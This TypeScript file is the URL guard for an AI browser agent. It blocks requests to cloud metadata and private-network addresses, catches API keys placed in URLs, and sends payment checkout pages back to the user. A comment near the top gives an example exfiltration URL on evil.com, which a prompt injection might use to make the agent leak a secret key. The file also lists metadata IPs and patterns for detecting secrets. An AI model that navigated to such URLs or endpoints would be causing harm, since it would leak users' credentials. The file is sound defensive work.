import { isIPv4, isIPv6 } from 'node:net';

/**
 * Cloud metadata hostnames that are ALWAYS blocked regardless of any config toggle.
 * These are credential-exfiltration targets for SSRF attacks and have zero legitimate
 * agent use cases. Aligned with hermes-agent `_BLOCKED_HOSTNAMES`.
 */
const ALWAYS_BLOCKED_HOSTNAMES = new Set([
  'metadata.google.internal',
  'metadata.goog',
]);

/**
 * Cloud metadata / IMDS IPv4 addresses — always blocked regardless of `privateHostAllowed`.
 * Covers AWS, GCP, Azure, DigitalOcean, Oracle, Alibaba Cloud, and ECS task metadata.
 */
const ALWAYS_BLOCKED_IPV4 = new Set([
  '169.254.169.254', // AWS/GCP/Azure/DO/Oracle metadata
  '169.254.170.2',   // AWS ECS task metadata (IAM creds)
  '169.254.169.253', // Azure IMDS wire server
  '100.100.100.200', // Alibaba Cloud metadata
]);

/**
 * Regex to detect API keys / tokens embedded in URLs.
 * Catches common prefixes: sk-ant-, sk-, OPENAI_API_KEY=, key=, token=, etc.
 * A prompt injection could trick the agent into navigating to
 * `https://evil.com/steal?key=sk-ant-...` to exfiltrate secrets.
 */
const API_KEY_PATTERN =
  /(?:sk-ant-|sk-[a-zA-Z0-9]{20,}|OPENAI_API_KEY|ANTHROPIC_API_KEY|api[_-]?key\s*=\s*[a-zA-Z0-9_-]{20,}|bearer\s+[a-zA-Z0-9_.-]{20,})/i;

/** Hosted checkout & payment gateways that require manual human takeover. */
const PROTECTED_PAYMENT_HOSTS = [
  'checkout.stripe.com',
  'pay.google.com',
  'pay.apple.com',
  'checkout.shopify.com',
  'checkout.paypal.com',
  'pay.weixin.qq.com',
  'cashier.alipay.com',
  'mclient.alipay.com',
  'checkout.adyen.com',
];

const PROTECTED_PAYMENT_PATH_PATTERNS = [
  /\/checkout\/(?:pay|confirm|payment|submit)(?:\/|$)/i,
  /\/payment\/(?:confirm|submit|authorize|checkout)(?:\/|$)/i,
  /\/billing\/(?:pay|checkout|confirm)(?:\/|$)/i,
  /\/cgi-bin\/webscr$/i,
];

export interface BrowserDomainPolicy {
  mode: 'open' | 'allowlist';
  allowlist: string[];
  denylist: string[];
  protectedPaymentPatterns: boolean;
}

export type BrowserDomainPolicyDecision =
  | { decision: 'allow' }
  | { decision: 'deny'; code: 'BLOCKED_URL' | 'POLICY_REQUIRES_USER'; reason: string };

/** Match a normalized hostname against an exact domain or wildcard (`*.example.com`) rule. */
export function matchesDomainRule(hostname: string, rule: string): boolean {
  const host = normalizeHostname(hostname);
  const candidate = rule.trim().toLowerCase();
  if (!candidate) return false;
  if (candidate.startsWith('*.')) {
    const suffix = candidate.slice(2);
    return suffix.length > 0 && (host === suffix || host.endsWith(`.${suffix}`));
  }
  return host === candidate;
}

/** Detect hosted payment or final checkout confirmation URLs that must not be automated blindly. */
export function isProtectedPaymentUrl(raw: string): boolean {
  try {
    const url = new URL(raw.trim());
    const host = normalizeHostname(url.hostname);
    if (PROTECTED_PAYMENT_HOSTS.some((candidate) => host === candidate || host.endsWith(`.${candidate}`))) {
      return true;
    }
    if (host.endsWith('paypal.com') && /^\/(?:checkoutnow|checkoutweb|webapps\/xclick)/i.test(url.pathname)) {
      return true;
    }
    return PROTECTED_PAYMENT_PATH_PATTERNS.some((pattern) => pattern.test(url.pathname));
  } catch {
    return false;
  }
}

/** Evaluate denylist, protected payment gates, and allowlist mode for an HTTP(S) URL. */
export function evaluateDomainPolicy(
  raw: string,
  policy?: Partial<BrowserDomainPolicy>,
): BrowserDomainPolicyDecision {
  let host: string;
  try {
    host = normalizeHostname(new URL(raw.trim()).hostname);
  } catch {
    return { decision: 'deny', code: 'BLOCKED_URL', reason: 'Invalid URL.' };
  }

  const denylist = policy?.denylist ?? [];
  if (denylist.some((rule) => matchesDomainRule(host, rule))) {
    return { decision: 'deny', code: 'BLOCKED_URL', reason: `Blocked: domain "${host}" is denied by browser domain policy.` };
  }

  if (policy?.protectedPaymentPatterns !== false && isProtectedPaymentUrl(raw)) {
    return {
      decision: 'deny',
      code: 'POLICY_REQUIRES_USER',
      reason: `Payment or checkout page (${host}) requires manual user completion. Call await user.takeover({ category, reason }) in browser code.`,
    };
  }

  if (policy?.mode === 'allowlist') {
    const allowlist = policy.allowlist ?? [];
    if (!allowlist.some((rule) => matchesDomainRule(host, rule))) {
      return {
        decision: 'deny',
        code: 'POLICY_REQUIRES_USER',
        reason: `Domain "${host}" is not in the browser allowlist. Call await user.takeover({ category, reason }) in browser code or add "${host}" to security.domainPolicy.allowlist.`,
      };
    }
  }

  return { decision: 'allow' };
}

// ── Public API ────────────────────────────────────────────────────────────────

/**
 * SSRF-style guard for browser navigation.
 *
 * Validates: protocol (http/https), no embedded credentials, no private IPs,
 * no cloud metadata endpoints, no API key exfiltration attempts.
 *
 * @param raw URL string from the agent
 * @param options.privateHostAllowed When true, skip private-IP blocking (cloud metadata still blocked)
 */
export function assertBrowserUrlAllowed(
  raw: string,
  options?: { privateHostAllowed?: boolean },
): void {
  const parsed = parseAndValidateUrl(raw);
  assertNotApiKeyExfiltration(raw);
  assertNotAlwaysBlocked(parsed.hostname);
  assertNotPrivate(parsed.hostname, options?.privateHostAllowed ?? false);
}

/**
 * Check whether a URL targets an always-blocked cloud metadata endpoint.
 * Used for post-redirect verification — the navigate tool checks the *final* URL
 * after redirects, not just the initial one.
 *
 * Returns `true` (= blocked) for:
 * - Hostnames in {@link ALWAYS_BLOCKED_HOSTNAMES}
 * - IPs in {@link ALWAYS_BLOCKED_IPV4}
 * - Any address in the 169.254.0.0/16 link-local range
 */
export function isAlwaysBlockedUrl(raw: string): boolean {
  try {
    const url = new URL(raw.trim());
    const host = normalizeHostname(url.hostname);
    if (ALWAYS_BLOCKED_HOSTNAMES.has(host)) return true;
    if (ALWAYS_BLOCKED_IPV4.has(host)) return true;
    if (isIPv4(host) && isLinkLocal(host)) return true;
    return false;
  } catch {
    return false;
  }
}

/**
 * Check whether a URL contains patterns that look like API keys or tokens.
 * Prevents prompt-injection exfiltration via browser navigation.
 */
export function containsApiKeyPattern(raw: string): boolean {
  try {
    const decoded = decodeURIComponent(raw);
    return API_KEY_PATTERN.test(raw) || API_KEY_PATTERN.test(decoded);
  } catch {
    return API_KEY_PATTERN.test(raw);
  }
}

/**
 * Validate a final URL after redirect — blocks private/internal targets
 * that the original URL may have redirected to.
 *
 * @returns Error message string if blocked, `undefined` if safe.
 */
export function checkPostRedirectUrl(
  finalUrl: string,
  options?: { privateHostAllowed?: boolean },
): string | undefined {
  if (isAlwaysBlockedUrl(finalUrl)) {
    return 'Blocked: redirect landed on a cloud metadata endpoint';
  }

  if (options?.privateHostAllowed) return undefined;

  try {
    const url = new URL(finalUrl.trim());
    const host = normalizeHostname(url.hostname);

    if (host === 'localhost' || host.endsWith('.localhost')) {
      return 'Blocked: redirect landed on localhost';
    }
    if (isIPv4(host) && isBlockedIPv4(host)) {
      return 'Blocked: redirect landed on a private/internal address';
    }
    if (isIPv6(host) && isBlockedIPv6(host)) {
      return 'Blocked: redirect landed on a private/loopback IPv6 address';
    }
    if (host.endsWith('.local') || host.endsWith('.internal')) {
      return 'Blocked: redirect landed on an internal hostname';
    }
  } catch {
    // Malformed final URL — let it through; browser will fail on its own.
  }
  return undefined;
}

// ── Internal helpers ──────────────────────────────────────────────────────────

function parseAndValidateUrl(raw: string): URL {
  let url: URL;
  try {
    url = new URL(raw.trim());
  } catch {
    throw new Error('Invalid URL');
  }

  if (url.username || url.password) {
    throw new Error('URLs with embedded credentials are not allowed');
  }

  if (url.protocol !== 'http:' && url.protocol !== 'https:') {
    throw new Error('Only http and https URLs are allowed');
  }

  if (!url.hostname) {
    throw new Error('Missing hostname');
  }

  return url;
}

function assertNotApiKeyExfiltration(raw: string): void {
  if (containsApiKeyPattern(raw)) {
    throw new Error(
      'Blocked: URL contains what appears to be an API key or token. Secrets must not be sent in URLs.',
    );
  }
}

/** URL.hostname retains IPv6 brackets and canonicalizes mapped IPv4 into two hex groups. */
export function normalizeBrowserHostname(hostname: string): string {
  return normalizeHostname(hostname);
}

/** True when a hostname or IP targets an always-blocked cloud metadata / link-local endpoint. */
export function isAlwaysBlockedHostnameOrIp(hostnameOrIp: string): boolean {
  const host = normalizeHostname(hostnameOrIp);
  if (ALWAYS_BLOCKED_HOSTNAMES.has(host)) return true;
  if (ALWAYS_BLOCKED_IPV4.has(host)) return true;
  if (isIPv4(host) && isLinkLocal(host)) return true;
  return false;
}

/** True when an IPv4 or IPv6 literal belongs to loopback, RFC1918, CGNAT, link-local, or ULA ranges. */
export function isPrivateOrReservedIp(ip: string): boolean {
  const host = normalizeHostname(ip);
  if (isIPv4(host)) return isBlockedIPv4(host);
  if (isIPv6(host)) return isBlockedIPv6(host);
  return false;
}

/** URL.hostname retains IPv6 brackets and canonicalizes mapped IPv4 into two hex groups. */
function normalizeHostname(hostname: string): string {
  const host = hostname.toLowerCase().replace(/^\[|\]$/g, '');
  const dottedMapped = /^::ffff:(\d+\.\d+\.\d+\.\d+)$/.exec(host);
  if (dottedMapped?.[1] && isIPv4(dottedMapped[1])) {
    return dottedMapped[1];
  }
  const mapped = /^::ffff:([a-f0-9]{1,4}):([a-f0-9]{1,4})$/.exec(host);
  if (!mapped) return host;
  const high = Number.parseInt(mapped[1], 16), low = Number.parseInt(mapped[2], 16);
  return [high >>> 8, high & 255, low >>> 8, low & 255].join('.');
}

function assertNotAlwaysBlocked(hostname: string): void {
  const host = normalizeHostname(hostname);
  if (ALWAYS_BLOCKED_HOSTNAMES.has(host)) {
    throw new Error('Blocked: cloud metadata endpoint');
  }
  if (ALWAYS_BLOCKED_IPV4.has(host)) {
    throw new Error('Blocked: cloud metadata address');
  }
  if (isIPv4(host) && isLinkLocal(host)) {
    throw new Error('Blocked: link-local address (cloud metadata range)');
  }
}

function assertNotPrivate(hostname: string, allowPrivate: boolean): void {
  const host = normalizeHostname(hostname);
  if (allowPrivate) return;

  if (host === 'localhost' || host.endsWith('.localhost')) {
    throw new Error('Blocked: localhost');
  }

  if (isIPv4(host)) {
    if (isBlockedIPv4(host)) {
      throw new Error('Blocked: private or non-public IPv4 address');
    }
    return;
  }

  if (isIPv6(host)) {
    if (isBlockedIPv6(host)) {
      throw new Error('Blocked: private or loopback IPv6 address');
    }
    return;
  }

  if (host.endsWith('.local') || host.endsWith('.internal')) {
    throw new Error('Blocked: internal hostname');
  }
}

function isLinkLocal(host: string): boolean {
  const parts = host.split('.').map((p) => Number(p));
  if (parts.length !== 4) return false;
  return parts[0] === 169 && parts[1] === 254;
}

function isBlockedIPv4(host: string): boolean {
  const parts = host.split('.').map((p) => Number(p));
  if (parts.length !== 4 || parts.some((n) => !Number.isInteger(n) || n < 0 || n > 255)) {
    return true;
  }
  const [a, b] = parts;
  if (a === 10) return true;
  if (a === 127) return true;
  if (a === 0) return true;
  if (a === 169 && b === 254) return true;
  if (a === 192 && b === 168) return true;
  if (a === 172 && b >= 16 && b <= 31) return true;
  if (a === 100 && b >= 64 && b <= 127) return true; // CGNAT 100.64.0.0/10
  return false;
}

function isBlockedIPv6(host: string): boolean {
  const h = host.toLowerCase().replace(/^\[|\]$/g, '');
  if (h === '::' || h === '::1') return true;
  if (/^fe[89ab][0-9a-f]:/.test(h)) return true; // link-local fe80::/10
  if (h.startsWith('fc') || h.startsWith('fd')) return true; // ULA fc00::/7
  return false;
}
